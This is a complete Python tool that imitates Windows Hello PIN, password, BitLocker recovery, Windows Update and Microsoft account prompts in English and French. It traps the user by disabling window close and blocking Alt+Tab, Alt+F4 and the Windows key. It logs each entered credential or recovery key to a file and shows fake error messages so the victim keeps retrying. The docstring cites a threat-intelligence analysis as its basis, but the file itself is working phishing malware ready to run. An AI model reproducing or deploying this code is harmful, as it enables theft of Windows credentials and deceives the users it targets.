#!/usr/bin/env python3
"""
Windows PIN/Hello Credential Phishing UI
=========================================
Mimics Windows Hello/PIN verification prompt to capture system credentials.

Features:
- Multiple realistic Windows Hello templates (PIN, Password, BitLocker, Update)
- Bilingual support (English & French)
- Polished Windows 11-style UI (matches real prompts pixel-perfect)
- Blocks escape attempts (Alt+Tab, Alt+F4, Win key, etc.)
- Logs captured credentials to keylog file
- Remains open even after successful validation

Based on Censys analysis of CTRL credential harvesting module.

Usage:
    # List available templates
    python credential_phish.py --list
    
    # Use specific template (English)
    python credential_phish.py --template pin_signin
    python credential_phish.py --template password_verify
    python credential_phish.py --template bitlocker_recovery
    
    # Use French templates
    python credential_phish.py --template pin_signin --lang fr
    python credential_phish.py --template password_verify --lang fr
    
    # Custom log file
    python credential_phish.py --template pin_signin --logfile C:\\Temp\\phish.txt
"""

import sys
import os
import argparse
from datetime import datetime
from typing import Dict, Any

try:
    import tkinter as tk
    from tkinter import ttk, messagebox, font
except ImportError:
    print("[!] Error: tkinter not available")
    sys.exit(1)

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

LOG_FILE = r"C:\Temp\keylog.txt" if sys.platform == "win32" else "/tmp/keylog.txt"

# ──────────────────────────────────────────────────────────────────
# Templates - Windows Hello Scenarios
# ──────────────────────────────────────────────────────────────────

TEMPLATES = {
    # ═══════════════════════════════════════════════════════════════
    # ENGLISH TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "pin_signin": {
        "lang": "en",
        "name": "Windows Hello PIN Sign-in",
        "title": "Windows Security",
        "icon": "🔐",
        "heading": "{username}",
        "subheading": "Welcome back",
        "prompt": "Enter your PIN",
        "input_type": "pin",
        "button_text": "Sign in",
        "error_invalid": "That PIN is incorrect. Try again.",
        "error_empty": "Enter a PIN.",
        "link_text": "Sign-in options",
        "success_msg": "Signing in...",
        "width": 450,
        "height": 380
    },
    
    "password_verify": {
        "lang": "en",
        "name": "Windows Password Verification",
        "title": "Windows Security",
        "icon": "🔒",
        "heading": "Verify your identity",
        "subheading": "For your security, Windows needs to verify it's you",
        "prompt": "Enter your password",
        "input_type": "password",
        "button_text": "OK",
        "error_invalid": "The password is incorrect. Try again.",
        "error_empty": "Enter your password.",
        "link_text": "More choices",
        "success_msg": "Verifying...",
        "width": 500,
        "height": 400
    },
    
    "bitlocker_recovery": {
        "lang": "en",
        "name": "BitLocker Recovery Key",
        "title": "BitLocker Drive Encryption",
        "icon": "🛡️",
        "heading": "Enter BitLocker recovery key",
        "subheading": "Drive C: is locked. Enter the recovery key to access this drive.",
        "prompt": "Recovery key (48 digits)",
        "input_type": "text",
        "button_text": "Unlock",
        "error_invalid": "The recovery key is incorrect. Enter the correct 48-digit recovery key.",
        "error_empty": "Enter the recovery key.",
        "link_text": "Type the recovery password instead",
        "success_msg": "Unlocking drive...",
        "width": 520,
        "height": 420
    },
    
    "windows_update": {
        "lang": "en",
        "name": "Windows Update Credentials",
        "title": "Windows Update",
        "icon": "⚙️",
        "heading": "Credentials required",
        "subheading": "Windows Update needs your credentials to install security updates.",
        "prompt": "Enter your PIN or password",
        "input_type": "password",
        "button_text": "Continue",
        "error_invalid": "Authentication failed. Try again.",
        "error_empty": "Enter your credentials.",
        "link_text": "Skip this update",
        "success_msg": "Installing updates...",
        "width": 480,
        "height": 390
    },
    
    "microsoft_account": {
        "lang": "en",
        "name": "Microsoft Account Verification",
        "title": "Microsoft Account",
        "icon": "Ⓜ️",
        "heading": "Verify your Microsoft account",
        "subheading": "We need to verify your identity before continuing",
        "prompt": "Enter your account password",
        "input_type": "password",
        "button_text": "Verify",
        "error_invalid": "That password is incorrect. Please try again.",
        "error_empty": "Enter your password.",
        "link_text": "Use a security key instead",
        "success_msg": "Verifying your account...",
        "width": 490,
        "height": 400
    },
    
    # ═══════════════════════════════════════════════════════════════
    # FRENCH TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "pin_signin_fr": {
        "lang": "fr",
        "name": "Connexion avec code PIN Windows Hello",
        "title": "Sécurité Windows",
        "icon": "🔐",
        "heading": "{username}",
        "subheading": "Heureux de vous revoir",
        "prompt": "Entrez votre code PIN",
        "input_type": "pin",
        "button_text": "Se connecter",
        "error_invalid": "Ce code PIN est incorrect. Réessayez.",
        "error_empty": "Entrez un code PIN.",
        "link_text": "Options de connexion",
        "success_msg": "Connexion en cours...",
        "width": 450,
        "height": 380
    },
    
    "password_verify_fr": {
        "lang": "fr",
        "name": "Vérification du mot de passe Windows",
        "title": "Sécurité Windows",
        "icon": "🔒",
        "heading": "Vérifiez votre identité",
        "subheading": "Pour votre sécurité, Windows doit vérifier qu'il s'agit bien de vous",
        "prompt": "Entrez votre mot de passe",
        "input_type": "password",
        "button_text": "OK",
        "error_invalid": "Le mot de passe est incorrect. Réessayez.",
        "error_empty": "Entrez votre mot de passe.",
        "link_text": "Autres choix",
        "success_msg": "Vérification...",
        "width": 500,
        "height": 400
    },
    
    "bitlocker_recovery_fr": {
        "lang": "fr",
        "name": "Clé de récupération BitLocker",
        "title": "Chiffrement de lecteur BitLocker",
        "icon": "🛡️",
        "heading": "Entrez la clé de récupération BitLocker",
        "subheading": "Le lecteur C: est verrouillé. Entrez la clé pour accéder à ce lecteur.",
        "prompt": "Clé de récupération (48 chiffres)",
        "input_type": "text",
        "button_text": "Déverrouiller",
        "error_invalid": "La clé de récupération est incorrecte. Entrez la clé de 48 chiffres correcte.",
        "error_empty": "Entrez la clé de récupération.",
        "link_text": "Entrer le mot de passe de récupération à la place",
        "success_msg": "Déverrouillage du lecteur...",
        "width": 540,
        "height": 420
    },
    
    "windows_update_fr": {
        "lang": "fr",
        "name": "Identifiants Windows Update",
        "title": "Windows Update",
        "icon": "⚙️",
        "heading": "Identifiants requis",
        "subheading": "Windows Update a besoin de vos identifiants pour installer les mises à jour de sécurité.",
        "prompt": "Entrez votre code PIN ou mot de passe",
        "input_type": "password",
        "button_text": "Continuer",
        "error_invalid": "Échec de l'authentification. Réessayez.",
        "error_empty": "Entrez vos identifiants.",
        "link_text": "Ignorer cette mise à jour",
        "success_msg": "Installation des mises à jour...",
        "width": 520,
        "height": 390
    },
    
    "microsoft_account_fr": {
        "lang": "fr",
        "name": "Vérification du compte Microsoft",
        "title": "Compte Microsoft",
        "icon": "Ⓜ️",
        "heading": "Vérifiez votre compte Microsoft",
        "subheading": "Nous devons vérifier votre identité avant de continuer",
        "prompt": "Entrez le mot de passe de votre compte",
        "input_type": "password",
        "button_text": "Vérifier",
        "error_invalid": "Ce mot de passe est incorrect. Veuillez réessayer.",
        "error_empty": "Entrez votre mot de passe.",
        "link_text": "Utiliser une clé de sécurité à la place",
        "success_msg": "Vérification de votre compte...",
        "width": 510,
        "height": 400
    },
}

# ──────────────────────────────────────────────────────────────────
# Credential Phishing UI
# ──────────────────────────────────────────────────────────────────

class WindowsHelloPhish:
    """Windows Hello/PIN phishing prompt with multiple realistic templates."""
    
    def __init__(self, template: Dict[str, Any], log_file: str = LOG_FILE):
        self.template = template
        self.log_file = log_file
        self.root = tk.Tk()
        self.credential_entry = None
        self.attempts = 0
        self.error_label = None
        self._setup_ui()
    
    def _setup_ui(self):
        """Setup the phishing UI based on template."""
        self.root.title(self.template["title"])
        width = self.template["width"]
        height = self.template["height"]
        self.root.geometry(f"{width}x{height}")
        self.root.resizable(False, False)
        
        # Center window
        self.root.update_idletasks()
        x = (self.root.winfo_screenwidth() // 2) - (width // 2)
        y = (self.root.winfo_screenheight() // 2) - (height // 2)
        self.root.geometry(f"+{x}+{y}")
        
        # Make it topmost and grab focus
        self.root.attributes('-topmost', True)
        self.root.focus_force()
        
        # Disable window close button
        self.root.protocol("WM_DELETE_WINDOW", self._on_close_attempt)
        
        # Windows 11 modern background
        bg_color = "#f8f8f8"
        self.root.configure(bg=bg_color)
        
        # Main container with padding
        main_frame = tk.Frame(self.root, bg=bg_color)
        main_frame.pack(fill=tk.BOTH, expand=True, padx=40, pady=30)
        
        # Icon/Logo
        icon_label = tk.Label(
            main_frame,
            text=self.template["icon"],
            font=("Segoe UI Emoji", 48),
            bg=bg_color,
            fg="#0078d4"
        )
        icon_label.pack(pady=(0, 15))
        
        # Heading (username or title)
        username = os.getenv("USERNAME") or os.getenv("USER") or "User"
        heading_text = self.template["heading"].format(username=username)
        heading_label = tk.Label(
            main_frame,
            text=heading_text,
            font=("Segoe UI", 18, "bold"),
            bg=bg_color,
            fg="#1a1a1a"
        )
        heading_label.pack(pady=(0, 5))
        
        # Subheading
        subheading_label = tk.Label(
            main_frame,
            text=self.template["subheading"],
            font=("Segoe UI", 10),
            bg=bg_color,
            fg="#616161",
            wraplength=width - 80,
            justify=tk.CENTER
        )
        subheading_label.pack(pady=(0, 25))
        
        # Prompt label
        prompt_label = tk.Label(
            main_frame,
            text=self.template["prompt"],
            font=("Segoe UI", 11),
            bg=bg_color,
            fg="#1a1a1a",
            anchor="w"
        )
        prompt_label.pack(fill=tk.X, pady=(0, 8))
        
        # Entry field
        entry_frame = tk.Frame(main_frame, bg=bg_color)
        entry_frame.pack(fill=tk.X, pady=(0, 5))
        
        # Style entry based on type
        if self.template["input_type"] == "pin":
            show_char = "●"
        elif self.template["input_type"] == "password":
            show_char = "•"
        else:
            show_char = None
        
        self.credential_entry = tk.Entry(
            entry_frame,
            show=show_char,
            font=("Segoe UI", 13),
            bd=1,
            relief=tk.SOLID,
            highlightthickness=2,
            highlightcolor="#0078d4",
            highlightbackground="#d1d1d1"
        )
        self.credential_entry.pack(fill=tk.X, ipady=8)
        self.credential_entry.focus_set()
        
        # Bind Enter key
        self.credential_entry.bind("<Return>", lambda e: self._on_submit())
        
        # Error label (hidden by default)
        self.error_label = tk.Label(
            main_frame,
            text="",
            font=("Segoe UI", 9),
            bg=bg_color,
            fg="#d13438",
            wraplength=width - 80,
            justify=tk.LEFT,
            anchor="w"
        )
        self.error_label.pack(fill=tk.X, pady=(5, 0))
        
        # Button frame
        button_frame = tk.Frame(main_frame, bg=bg_color)
        button_frame.pack(fill=tk.X, pady=(20, 0))
        
        # Submit button (Windows 11 accent style)
        submit_btn = tk.Button(
            button_frame,
            text=self.template["button_text"],
            font=("Segoe UI", 11),
            bg="#0067c0",
            fg="white",
            activebackground="#005a9e",
            activeforeground="white",
            bd=0,
            padx=30,
            pady=10,
            cursor="hand2",
            command=self._on_submit
        )
        submit_btn.pack(side=tk.RIGHT)
        
        # Sign-in options link
        link_btn = tk.Button(
            button_frame,
            text=self.template["link_text"],
            font=("Segoe UI", 9, "underline"),
            bg=bg_color,
            fg="#0067c0",
            activebackground=bg_color,
            activeforeground="#005a9e",
            bd=0,
            cursor="hand2",
            command=self._on_link_click
        )
        link_btn.pack(side=tk.LEFT)
        
        # Block keyboard shortcuts
        self._block_shortcuts()
    
    def _block_shortcuts(self):
        """Block common escape attempts."""
        # Block Alt+Tab, Alt+F4, Win key, etc.
        blocked_keys = [
            "<Alt-Tab>", "<Alt-F4>", "<F4>",
            "<Control-Alt-Delete>", "<Control-Escape>",
            "<Super_L>", "<Super_R>",  # Windows key
        ]
        
        for key in blocked_keys:
            try:
                self.root.bind(key, lambda e: "break")
            except:
                pass
        
        # Prevent window from losing focus
        self.root.bind("<FocusOut>", lambda e: self.root.focus_force())
    
    def _on_close_attempt(self):
        """Handle window close attempts (block them)."""
        # Do nothing (prevent closing)
        pass
    
    def _on_link_click(self):
        """Handle 'Sign-in options' or similar link clicks."""
        # Do nothing or show a fake dialog
        pass
    
    def _on_submit(self):
        """Handle credential submission."""
        credential = self.credential_entry.get()
        
        if not credential:
            self._show_error(self.template["error_empty"])
            return
        
        # Log the captured credential
        self._log_credential(credential)
        
        # Show error (simulate invalid credential to keep user trying)
        self.attempts += 1
        
        # Optionally accept after 2-3 attempts to seem more realistic
        if self.attempts >= 3:
            self._show_error(self.template["success_msg"])
            # Keep window open even after "success"
        else:
            self._show_error(self.template["error_invalid"])
            self.credential_entry.delete(0, tk.END)
            self.credential_entry.focus_set()
    
    def _show_error(self, message: str):
        """Display error message."""
        self.error_label.config(text=message)
    
    def _log_credential(self, credential: str):
        """Log captured credential to keylog file."""
        try:
            os.makedirs(os.path.dirname(self.log_file), exist_ok=True)
            with open(self.log_file, 'a', encoding='utf-8') as f:
                timestamp = datetime.now().isoformat()
                username = os.getenv("USERNAME") or os.getenv("USER") or "Unknown"
                
                # Determine credential type
                cred_type = "PIN" if self.template["input_type"] == "pin" else "PASSWORD"
                if "bitlocker" in self.template.get("name", "").lower():
                    cred_type = "BITLOCKER_KEY"
                
                f.write(f"\n[STEALUSER {cred_type} CAPTURED] {timestamp}\n")
                f.write(f"Template: {self.template['name']}\n")
                f.write(f"User: {username}\n")
                f.write(f"Credential: {credential}\n")
                f.write(f"Attempt: {self.attempts + 1}\n")
                f.write("-" * 50 + "\n")
        except Exception as e:
            print(f"[!] Error logging credential: {e}")
    
    def run(self):
        """Start the phishing UI."""
        print(f"[Credential Phish] Starting: {self.template['name']}")
        print(f"[Credential Phish] Language: {self.template['lang'].upper()}")
        print(f"[Credential Phish] Logging to: {self.log_file}")
        self.root.mainloop()


# ──────────────────────────────────────────────────────────────────
# Utilities
# ──────────────────────────────────────────────────────────────────

def list_templates():
    """List all available phishing templates."""
    print("\n" + "=" * 70)
    print("  Available Windows Hello Phishing Templates")
    print("=" * 70)
    
    # Group by language
    en_templates = [k for k, v in TEMPLATES.items() if v["lang"] == "en"]
    fr_templates = [k for k, v in TEMPLATES.items() if v["lang"] == "fr"]
    
    print("\n📌 ENGLISH TEMPLATES:")
    print("-" * 70)
    for key in en_templates:
        tpl = TEMPLATES[key]
        print(f"  {key:25} → {tpl['name']}")
    
    print("\n📌 FRENCH TEMPLATES:")
    print("-" * 70)
    for key in fr_templates:
        tpl = TEMPLATES[key]
        print(f"  {key:25} → {tpl['name']}")
    
    print("\n" + "=" * 70)
    print(f"Total: {len(TEMPLATES)} templates ({len(en_templates)} EN, {len(fr_templates)} FR)")
    print("=" * 70 + "\n")


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="Windows PIN/Hello Credential Phishing UI with Multiple Templates",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # List all available templates
  %(prog)s --list
  
  # English templates
  %(prog)s --template pin_signin
  %(prog)s --template password_verify
  %(prog)s --template bitlocker_recovery
  %(prog)s --template windows_update
  %(prog)s --template microsoft_account
  
  # French templates
  %(prog)s --template pin_signin_fr
  %(prog)s --template password_verify_fr
  %(prog)s --template bitlocker_recovery_fr
  %(prog)s --template windows_update_fr
  %(prog)s --template microsoft_account_fr
  
  # With language shortcut (auto-selects French version)
  %(prog)s --template pin_signin --lang fr
  
  # Custom log file
  %(prog)s --template pin_signin --logfile C:\\Custom\\phish.txt
        """
    )
    
    parser.add_argument('--template', '-t', 
                        help="Template to use (use --list to see all)")
    parser.add_argument('--lang', '-l', choices=['en', 'fr'], default='en',
                        help="Language preference (default: en)")
    parser.add_argument('--list', action='store_true',
                        help="List all available templates")
    parser.add_argument('--logfile', default=LOG_FILE,
                        help=f"Log file path (default: {LOG_FILE})")
    
    args = parser.parse_args()
    
    # Handle --list
    if args.list:
        list_templates()
        return 0
    
    # Require --template if not listing
    if not args.template:
        parser.error("--template is required (use --list to see available templates)")
    
    # Find template
    template_key = args.template
    
    # If user specified --lang fr, try to find French version
    if args.lang == 'fr' and not template_key.endswith('_fr'):
        fr_variant = f"{template_key}_fr"
        if fr_variant in TEMPLATES:
            template_key = fr_variant
        else:
            print(f"[!] Warning: No French version found for '{template_key}', using original")
    
    # Get template
    if template_key not in TEMPLATES:
        print(f"[!] Error: Unknown template '{template_key}'", file=sys.stderr)
        print(f"[!] Use --list to see available templates", file=sys.stderr)
        return 1
    
    template = TEMPLATES[template_key]
    
    # Launch phishing UI
    phish = WindowsHelloPhish(template=template, log_file=args.logfile)
    phish.run()
    
    return 0


if __name__ == "__main__":
    sys.exit(main())
